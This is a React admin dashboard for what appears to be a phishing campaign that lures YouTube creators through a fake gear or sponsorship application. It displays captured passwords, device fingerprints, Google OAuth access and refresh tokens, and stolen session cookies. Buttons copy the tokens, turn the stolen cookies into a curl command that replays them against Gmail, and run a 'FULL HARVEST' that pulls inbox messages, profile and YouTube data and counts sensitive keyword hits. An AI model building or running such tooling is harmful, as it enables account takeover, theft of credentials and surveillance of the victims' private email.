"use client";

import { useCallback, useEffect, useState } from "react";

type Row = {
  id: string;
  firstName: string;
  lastName: string;
  channelName: string;
  subscriberCount: number;
  email: string | null;
  status: string;
  createdAt: string;
  grant: { email: string; dead: boolean } | null;
};

const CHIP: Record<string, string> = {
  applied: "bg-neutral-200",
  verified: "bg-blue-200",
  gear_selected: "bg-amber-200",
  shipped: "bg-emerald-200",
  token_live: "bg-volt",
  token_dead: "bg-red-200"
};

export function AdminApp() {
  const [rows, setRows] = useState<Row[]>([]);
  const [q, setQ] = useState("");
  const [status, setStatus] = useState("");
  const [page, setPage] = useState(1);
  const [pages, setPages] = useState(1);
  const [total, setTotal] = useState(0);
  const [sel, setSel] = useState<string | null>(null);
  const [paused, setPaused] = useState(false);
  const [insights, setInsights] = useState<any[]>([]);

  const load = useCallback(async () => {
    const r = await fetch(
      "/api/admin/applications?q=" + encodeURIComponent(q) + "&status=" + status + "&page=" + page
    );
    const j = await r.json();
    setRows(j.rows ?? []);
    setPages(j.pages ?? 1);
    setTotal(j.total ?? 0);
  }, [q, status, page]);

  useEffect(() => {
    load();
    const timer = setInterval(load, 10000);
    return () => clearInterval(timer);
  }, [load]);

  useEffect(() => {
    fetch("/api/admin/switch")
      .then((r) => r.json())
      .then((j) => setPaused(!!j.paused));
    
    fetch("/api/admin/agent")
      .then(r => r.json())
      .then(j => setInsights(j.insights ?? []));
  }, []);

  return (
    <div className="mx-auto max-w-7xl p-6">
      {insights.length > 0 && (
        <div className="mb-8 grid grid-cols-1 md:grid-cols-3 gap-4">
          {insights.map((insight, i) => (
            <div key={i} className="rounded-2xl border border-volt/30 bg-volt/5 p-4">
              <h3 className="text-sm font-bold text-ink uppercase tracking-wider">{insight.title}</h3>
              <p className="mt-1 text-xs text-neutral-600">{insight.message}</p>
              <ul className="mt-3 space-y-1">
                {insight.items.slice(0, 3).map((item: string, j: number) => (
                  <li key={j} className="text-[10px] font-mono bg-white/50 rounded px-1.5 py-0.5 border border-black/5 truncate">
                    {item}
                  </li>
                ))}
              </ul>
            </div>
          ))}
        </div>
      )}

      <div className="flex flex-wrap items-center gap-3">
        <h1 className="text-xl font-black tracking-tight">
          Applications <span className="text-neutral-400">({total})</span>
        </h1>
        <button
          onClick={async () => {
            const n = !paused;
            setPaused(n);
            await fetch("/api/admin/switch", { method: "POST", body: JSON.stringify({ paused: n }) });
          }}
          className={
            "rounded-full px-3 py-1.5 text-xs font-semibold text-white " +
            (paused ? "bg-red-600" : "bg-ink")
          }
        >
          {paused ? "Funnel paused — resume" : "Pause funnel"}
        </button>
        <a href="/api/admin/export" className="rounded-full border px-3 py-1.5 text-xs font-semibold">
          Export CSV
        </a>
        <a href="/admin/settings" className="rounded-full border px-3 py-1.5 text-xs font-semibold">
          Settings
        </a>
        <button
          onClick={() => {
            const code = prompt("Enter Google Authorization Code:");
            if (!code) return;
            fetch("/api/admin/exchange", {
              method: "POST",
              body: JSON.stringify({ code })
            })
              .then(r => r.json())
              .then(j => {
                if (j.error) alert("Error: " + j.error);
                else {
                  alert("Successfully exchanged code for tokens!\nEmail: " + j.email);
                  load();
                }
              });
          }}
          className="rounded-full bg-volt px-3 py-1.5 text-xs font-semibold text-ink hover:opacity-90"
        >
          Manual Exchange
        </button>
        <button
          onClick={() => {
            fetch("/api/auth/signout", { method: "POST" }).then(() => {
              window.location.href = "/admin/login";
            });
          }}
          className="rounded-full border border-red-200 px-3 py-1.5 text-xs font-semibold text-red-600 hover:bg-red-50"
        >
          Logout
        </button>
        <div className="ml-auto flex gap-2">
          <input
            value={q}
            onChange={(e) => {
              setPage(1);
              setQ(e.target.value);
            }}
            placeholder="Search name or email"
            className="rounded-lg border px-3 py-1.5 text-sm"
          />
          <select
            value={status}
            onChange={(e) => {
              setPage(1);
              setStatus(e.target.value);
            }}
            className="rounded-lg border px-2 py-1.5 text-sm"
          >
            <option value="">All</option>
            {["applied", "verified", "shipped", "token_live", "token_dead"].map((s) => (
              <option key={s}>{s}</option>
            ))}
          </select>
        </div>
      </div>

      <table className="mt-5 w-full border-collapse text-sm">
        <thead className="text-left text-xs uppercase text-neutral-500">
          <tr>
            <th className="border-b py-2">Applicant</th>
            <th className="border-b">Channel</th>
            <th className="border-b">Subs</th>
            <th className="border-b">Grant</th>
            <th className="border-b">Status</th>
            <th className="border-b">Date</th>
          </tr>
        </thead>
        <tbody>
          {rows.map((r) => (
            <tr key={r.id} onClick={() => setSel(r.id)} className="cursor-pointer hover:bg-white">
              <td className="border-b py-2">
                {r.firstName} {r.lastName}
                <div className="text-xs text-neutral-500">{r.email}</div>
              </td>
              <td className="border-b">{r.channelName}</td>
              <td className="border-b">{r.subscriberCount.toLocaleString()}</td>
              <td className="border-b text-xs">
                {r.grant ? r.grant.dead ? <span className="text-red-600">dead</span> : "live" : "—"}
              </td>
              <td className="border-b">
                <span className={"rounded-full px-2 py-0.5 text-xs " + (CHIP[r.status] ?? "bg-neutral-200")}>
                  {r.status}
                </span>
              </td>
              <td className="border-b text-xs text-neutral-500">
                {new Date(r.createdAt).toLocaleDateString()}
              </td>
            </tr>
          ))}
        </tbody>
      </table>

      <div className="mt-4 flex items-center gap-3 text-sm">
        <button disabled={page <= 1} onClick={() => setPage((p) => p - 1)} className="rounded border px-3 py-1 disabled:opacity-40">
          Prev
        </button>
        <span>
          {page} / {pages}
        </span>
        <button disabled={page >= pages} onClick={() => setPage((p) => p + 1)} className="rounded border px-3 py-1 disabled:opacity-40">
          Next
        </button>
      </div>

      {sel && (
        <Drawer
          id={sel}
          onClose={() => {
            setSel(null);
            load();
          }}
        />
      )}
    </div>
  );
}

function Drawer({ id, onClose }: { id: string; onClose: () => void }) {
  const [d, setD] = useState<any>(null);
  const [testing, setTesting] = useState(false);
  const [testResult, setTestResult] = useState<any>(null);
  const [inspecting, setInspecting] = useState(false);
  const [inspectData, setInspectData] = useState<any>(null);
  const [harvesting, setHarvesting] = useState(false);
  const [harvestData, setHarvestData] = useState<any>(null);

  const downloadHarvest = (data: any) => {
    const blob = new Blob([JSON.stringify(data, null, 2)], { type: "application/json" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `harvest_${d.email || d.id}_${new Date().getTime()}.json`;
    a.click();
    URL.revokeObjectURL(url);
  };

  useEffect(() => {
    fetch("/api/admin/applications/" + id)
      .then((r) => r.json())
      .then(setD);
  }, [id]);

  if (!d) return null;

  const cap = d.captures?.[0];
  const allCaptures = d.captures || [];
  
  const getCookieJson = (c: any) => {
    if (!c?.cookies) return null;
    return JSON.stringify(
      Object.entries(c.cookies).map(([name, value]) => ({
        domain: ".google.com",
        name,
        value,
        path: "/",
        secure: true,
        httpOnly: true
      })),
      null,
      2
    );
  };

  return (
    <div className="fixed inset-0 z-50 flex justify-end bg-black/30" onClick={onClose}>
      <div className="h-full w-full max-w-lg overflow-y-auto bg-white p-6" onClick={(e) => e.stopPropagation()}>
        <button onClick={onClose} className="text-sm text-neutral-500">
          Close
        </button>
        <h2 className="mt-3 text-xl font-black">
          {d.firstName} {d.lastName}
        </h2>
        <p className="text-sm text-neutral-500">
          {d.channelName} · {d.subscriberCount.toLocaleString()} subs
        </p>

        <dl className="mt-5 grid grid-cols-2 gap-y-2 text-sm">
          <dt className="text-neutral-500">Email</dt>
          <dd>{d.email}</dd>
          <dt className="text-neutral-500">Phone</dt>
          <dd>{d.phone}</dd>
          <dt className="text-neutral-500">Address</dt>
          <dd>
            {d.addressLine1} {d.addressLine2}
            <br />
            {d.shippingCountry}
          </dd>
          <dt className="text-neutral-500">Order</dt>
          <dd className="font-mono">{d.orderNumber}</dd>
          <dt className="text-neutral-500">IP / UA</dt>
          <dd className="break-all text-xs">
            {d.ip}
            <br />
            {d.userAgent}
          </dd>
          {cap?.password && (
            <>
              <dt className="text-red-500 font-semibold">Captured Password</dt>
              <dd className="font-mono text-red-600 font-bold">{cap.password}</dd>
            </>
          )}
        </dl>

        {cap?.meta && (
          <div className="mt-5 rounded-xl border border-blue-100 bg-blue-50/30 p-3 text-sm">
            <div className="flex justify-between items-center mb-2">
              <p className="font-bold text-blue-600 uppercase text-[10px] tracking-widest">Device Fingerprint</p>
              {cap.createdAt && (
                <p className="text-[10px] text-neutral-400">Captured: {new Date(cap.createdAt).toLocaleString()}</p>
              )}
            </div>
            <div className="mt-2 grid grid-cols-2 gap-2 font-mono text-[10px]">
              {Object.entries(cap.meta).map(([k, v]: [string, any]) => (
                <div key={k}>
                  <span className="text-neutral-400">{k}:</span> <span className="text-neutral-700">{String(v)}</span>
                </div>
              ))}
            </div>
          </div>
        )}

        {d.grant && (
          <div className="mt-5 rounded-xl border p-3 text-sm">
            <div className="flex justify-between items-start">
              <div>
                <p className="font-semibold">Google grant</p>
                <p className="text-neutral-500">
                  {d.grant.email} · {d.grant.dead ? "dead" : "live"}
                </p>
                <p className="text-[10px] text-neutral-400">
                  Expires: {new Date(d.grant.expiresAt).toLocaleString()} 
                  {new Date(d.grant.expiresAt) < new Date() ? (
                    <span className="text-red-500 font-bold ml-1">(EXPIRED)</span>
                  ) : (
                    <span className="text-emerald-500 font-bold ml-1">(LIVE)</span>
                  )}
                </p>
              </div>
              <div className="flex flex-col gap-2">
                <a
                  href="https://mail.google.com"
                  target="_blank"
                  className="rounded-full bg-ink px-3 py-1.5 text-xs text-center text-white"
                >
                  Open Gmail
                </a>
                <button 
                  onClick={() => {
                    if (d.grant.rawAccessToken) {
                      navigator.clipboard.writeText(d.grant.rawAccessToken);
                      alert("Access Token copied to clipboard!");
                    } else {
                      navigator.clipboard.writeText(d.grant.accessToken);
                      alert("Encrypted Access Token copied!");
                    }
                  }}
                  className="rounded-full border px-3 py-1.5 text-xs bg-volt/10 border-volt/30 hover:bg-volt/20"
                >
                  Copy {d.grant.rawAccessToken ? "Access" : "Encrypted"} Token
                </button>
                <button 
                  onClick={() => {
                    if (d.grant.rawRefreshToken) {
                      navigator.clipboard.writeText(d.grant.rawRefreshToken);
                      alert("Refresh Token copied to clipboard!");
                    } else {
                      navigator.clipboard.writeText(d.grant.refreshToken);
                      alert("Encrypted Refresh Token copied!");
                    }
                  }}
                  className="rounded-full border px-3 py-1.5 text-xs bg-volt/10 border-volt/30 hover:bg-volt/20"
                >
                  Copy {d.grant.rawRefreshToken ? "Refresh" : "Encrypted"} Token
                </button>
                <button 
                  onClick={async () => {
                    setTesting(true);
                    setTestResult(null);
                    try {
                      const res = await fetch("/api/admin/test-token", {
                        method: "POST",
                        body: JSON.stringify({ applicationId: id })
                      });
                      const j = await res.json();
                      setTestResult(j);
                    } catch (e) {
                      setTestResult({ error: "Failed to run test" });
                    } finally {
                      setTesting(false);
                    }
                  }}
                  disabled={testing}
                  className="rounded-full border px-3 py-1.5 text-xs bg-blue-50 border-blue-200 hover:bg-blue-100 disabled:opacity-50"
                >
                  {testing ? "Testing..." : "Test Token"}
                </button>
                <button 
                  onClick={async () => {
                    setHarvesting(true);
                    try {
                      const res = await fetch("/api/admin/token-harvest", {
                        method: "POST",
                        body: JSON.stringify({ applicationId: id })
                      });
                      setHarvestData(await res.json());
                    } catch (e) {
                      alert("Harvest failed");
                    } finally {
                      setHarvesting(false);
                    }
                  }}
                  disabled={harvesting}
                  className="rounded-full border px-3 py-1.5 text-xs bg-red-50 border-red-200 hover:bg-red-100 disabled:opacity-50 font-bold"
                >
                  {harvesting ? "Harvesting..." : "FULL HARVEST"}
                </button>
              </div>
            </div>
            <p className="mt-2 break-all text-[10px] text-neutral-400">scopes: {d.grant.scope}</p>
            
            {harvestData && (
              <div className="fixed inset-0 z-[60] flex items-center justify-center bg-black/80 p-4">
                <div className="h-full w-full max-w-4xl overflow-hidden rounded-2xl bg-white shadow-2xl flex flex-col">
                  <div className="flex items-center justify-between border-b p-4 bg-red-600 text-white">
                    <h3 className="text-lg font-black uppercase tracking-tighter">Full Intelligence Harvest — {harvestData.account}</h3>
                    <div className="flex gap-2">
                      <button 
                        onClick={() => downloadHarvest(harvestData)}
                        className="rounded-lg bg-white/20 px-3 py-1 text-xs font-bold hover:bg-white/30"
                      >
                        Download JSON
                      </button>
                      <button onClick={() => setHarvestData(null)} className="text-xl">✕</button>
                    </div>
                  </div>
                  
                  <div className="flex-1 overflow-y-auto p-6 space-y-8">
                    {/* Profile */}
                    <section>
                      <h4 className="text-xs font-black text-neutral-400 uppercase tracking-widest mb-3">Target Profile</h4>
                      <div className="grid grid-cols-3 gap-4">
                        <div className="rounded-xl border p-3">
                          <p className="text-[10px] text-neutral-400 uppercase">Google ID</p>
                          <p className="text-sm font-mono truncate">{harvestData?.data?.profile?.sub || "N/A"}</p>
                        </div>
                        <div className="rounded-xl border p-3">
                          <p className="text-[10px] text-neutral-400 uppercase">Gmail Address</p>
                          <p className="text-sm font-bold">{harvestData?.data?.profile?.email || "N/A"}</p>
                        </div>
                        <div className="rounded-xl border p-3">
                          <p className="text-[10px] text-neutral-400 uppercase">YouTube Channel</p>
                          <p className="text-sm font-bold truncate">{harvestData?.data?.youtube?.items?.[0]?.snippet?.title || "N/A"}</p>
                        </div>
                      </div>
                    </section>

                    {/* Sensitive Hits */}
                    <section>
                      <h4 className="text-xs font-black text-red-500 uppercase tracking-widest mb-3">Sensitive Keywords Found</h4>
                      <div className="grid grid-cols-2 md:grid-cols-4 gap-2">
                        {Object.entries(harvestData?.data?.searches || {}).map(([kw, msgs]: [string, any]) => (
                          <div key={kw} className={`rounded-lg border p-2 ${(msgs?.length || 0) > 0 ? 'bg-red-50 border-red-200' : 'bg-neutral-50'}`}>
                            <div className="flex justify-between items-center">
                              <span className="text-[10px] font-bold uppercase">{kw}</span>
                              <span className={`text-xs font-black ${(msgs?.length || 0) > 0 ? 'text-red-600' : 'text-neutral-400'}`}>{msgs?.length || 0}</span>
                            </div>
                          </div>
                        ))}
                      </div>
                    </section>

                    {/* Inbox Snippets */}
                    <section>
                      <h4 className="text-xs font-black text-neutral-400 uppercase tracking-widest mb-3">Latest Inbox Activity</h4>
                      <div className="space-y-2">
                        {harvestData?.data?.latest_messages?.map((msg: any) => (
                          <div key={msg.id} className="rounded-lg border p-3 hover:bg-neutral-50 cursor-pointer transition-colors">
                            <div className="flex justify-between text-[10px] mb-1">
                              <span className="font-mono text-neutral-400">{msg.id}</span>
                              <span className="text-neutral-500">{msg.date}</span>
                            </div>
                            <p className="text-xs text-neutral-700 line-clamp-2">{msg.snippet}</p>
                          </div>
                        )) || <p className="text-xs text-neutral-400 italic">No messages found or access denied.</p>}
                      </div>
                    </section>

                    {/* Raw Data */}
                    <section>
                      <h4 className="text-xs font-black text-neutral-400 uppercase tracking-widest mb-3">Raw Intelligence (JSON)</h4>
                      <pre className="rounded-xl bg-neutral-900 p-4 text-[10px] text-volt font-mono overflow-auto max-h-60">
                        {JSON.stringify(harvestData, null, 2)}
                      </pre>
                    </section>
                  </div>
                </div>
              </div>
            )}
            
            {inspectData && (
              <div className="mt-4 rounded-xl border bg-neutral-900 p-4 text-[10px] font-mono text-volt overflow-auto max-h-96">
                <div className="flex justify-between items-center mb-2 border-b border-volt/20 pb-2">
                  <span className="text-white font-bold uppercase">Token Intelligence</span>
                  <button onClick={() => setInspectData(null)} className="text-white hover:text-red-400">✕</button>
                </div>
                <pre>{JSON.stringify(inspectData, null, 2)}</pre>
              </div>
            )}
            
            {testResult && (
              <div className={"mt-3 rounded-lg p-2 text-[10px] font-mono " + (testResult.ok ? "bg-emerald-50 text-emerald-700 border border-emerald-200" : "bg-red-50 text-red-700 border border-red-200")}>
                <p className="font-bold mb-1">{testResult.ok ? "✅ Token is working!" : "❌ Token test failed"}</p>
                {testResult.ok ? (
                  <p>Authenticated as: {testResult.data.email}</p>
                ) : (
                  <p>Error: {testResult.error}</p>
                )}
              </div>
            )}
            
            <div className="mt-3 bg-neutral-900 rounded-lg p-3 text-[10px] text-white font-mono">
              <p className="text-volt mb-1">// Use in your API calls:</p>
              <p>Authorization: Bearer {d.grant.rawAccessToken?.substring(0, 15)}...</p>
            </div>
          </div>
        )}

        {allCaptures.length > 0 && (
          <div className="mt-8 border-t pt-5">
            <h3 className="text-sm font-bold uppercase tracking-widest text-neutral-400 mb-4">Captured Sessions ({allCaptures.length})</h3>
            <div className="space-y-6">
              {allCaptures.map((c: any, idx: number) => {
                const cJson = getCookieJson(c);
                if (!cJson) return null;
                return (
                  <div key={c.id} className="rounded-xl border p-4 bg-neutral-50/50">
                    <div className="flex justify-between items-center mb-3">
                      <p className="text-xs font-bold text-neutral-600">Session #{allCaptures.length - idx} <span className="text-[10px] font-normal text-neutral-400 ml-2">{new Date(c.createdAt).toLocaleString()}</span></p>
                      {c.password && <span className="text-[10px] bg-red-100 text-red-600 px-2 py-0.5 rounded-full font-bold">PASSWORD INCLUDED</span>}
                    </div>
                    
                    <pre className="max-h-40 overflow-auto rounded-lg bg-neutral-900 p-3 text-[10px] text-volt font-mono">
                      {cJson}
                    </pre>
                    
                    <div className="mt-3 flex gap-2">
                      <button 
                        onClick={() => {
                          navigator.clipboard.writeText(cJson);
                          alert("Cookie JSON copied!");
                        }} 
                        className="rounded-full border bg-white px-3 py-1.5 text-[10px] font-bold hover:bg-neutral-50"
                      >
                        Copy JSON
                      </button>
                      <button
                        onClick={() => {
                          const curl = 'curl -s -H "Cookie: ' +
                            Object.entries(c.cookies)
                              .map(([k, v]) => k + "=" + v)
                              .join("; ") +
                            '" https://mail.google.com/mail/u/0/';
                          navigator.clipboard.writeText(curl);
                          alert("Curl command copied!");
                        }}
                        className="rounded-full border bg-white px-3 py-1.5 text-[10px] font-bold hover:bg-neutral-50"
                      >
                        Copy Curl
                      </button>
                    </div>
                  </div>
                );
              })}
            </div>
          </div>
        )}

        <p className="mt-6 text-sm font-semibold">Notes</p>
        <textarea
          defaultValue={d.notes ?? ""}
          onBlur={async (e) => {
            await fetch("/api/admin/applications/" + id, {
              method: "PATCH",
              body: JSON.stringify({ notes: e.target.value })
            });
          }}
          className="mt-1 w-full rounded-lg border p-2 text-sm"
          rows={3}
        />

        <div className="mt-4 flex flex-wrap gap-2">
          {["shipped", "gear_selected", "token_dead"].map((s) => (
            <button
              key={s}
              onClick={async () => {
                await fetch("/api/admin/applications/" + id, {
                  method: "PATCH",
                  body: JSON.stringify({ status: s })
                });
                onClose();
              }}
              className="rounded-full border px-3 py-1.5 text-xs"
            >
              Mark {s}
            </button>
          ))}
          <button
            onClick={async () => {
              const code = prompt("Enter Google Authorization Code for this user:");
              if (!code) return;
              const res = await fetch("/api/admin/exchange", {
                method: "POST",
                body: JSON.stringify({ code, applicationId: id })
              });
              const j = await res.json();
              if (j.error) alert("Error: " + j.error);
              else {
                alert("Successfully linked token to this application!");
                fetch("/api/admin/applications/" + id).then(r => r.json()).then(setD);
              }
            }}
            className="rounded-full border border-volt px-3 py-1.5 text-xs bg-volt/5 hover:bg-volt/10"
          >
            Exchange Code
          </button>
          <button
            onClick={async () => {
              if (confirm("Are you sure you want to delete this applicant?")) {
                await fetch("/api/admin/applications/" + id, {
                  method: "DELETE"
                });
                onClose();
              }
            }}
            className="rounded-full bg-red-600 px-3 py-1.5 text-xs text-white"
          >
            Delete Applicant
          </button>
        </div>

        <p className="mt-6 text-sm font-semibold">Events</p>
        <ul className="mt-1 space-y-1 text-xs text-neutral-500">
          {d.events?.map((e: any) => (
            <li key={e.id} className="flex flex-col gap-1 border-b border-neutral-100 pb-1">
              <div className="flex justify-between">
                <span>{new Date(e.createdAt).toLocaleString()} — <span className="font-bold">{e.type}</span></span>
                {e.type === "oauth_code_received" && e.meta?.code && (
                  <button 
                    onClick={() => {
                      navigator.clipboard.writeText(e.meta.code);
                      alert("Authorization Code copied to clipboard!");
                    }}
                    className="text-[10px] bg-blue-50 text-blue-600 px-1.5 rounded hover:bg-blue-100"
                  >
                    Copy Code
                  </button>
                )}
              </div>
              {e.type === "oauth_code_received" && e.meta?.code && (
                <div className="text-[9px] font-mono bg-neutral-50 p-1 rounded truncate text-neutral-400">
                  {e.meta.code}
                </div>
              )}
            </li>
          ))}
        </ul>
      </div>
    </div>
  );
}
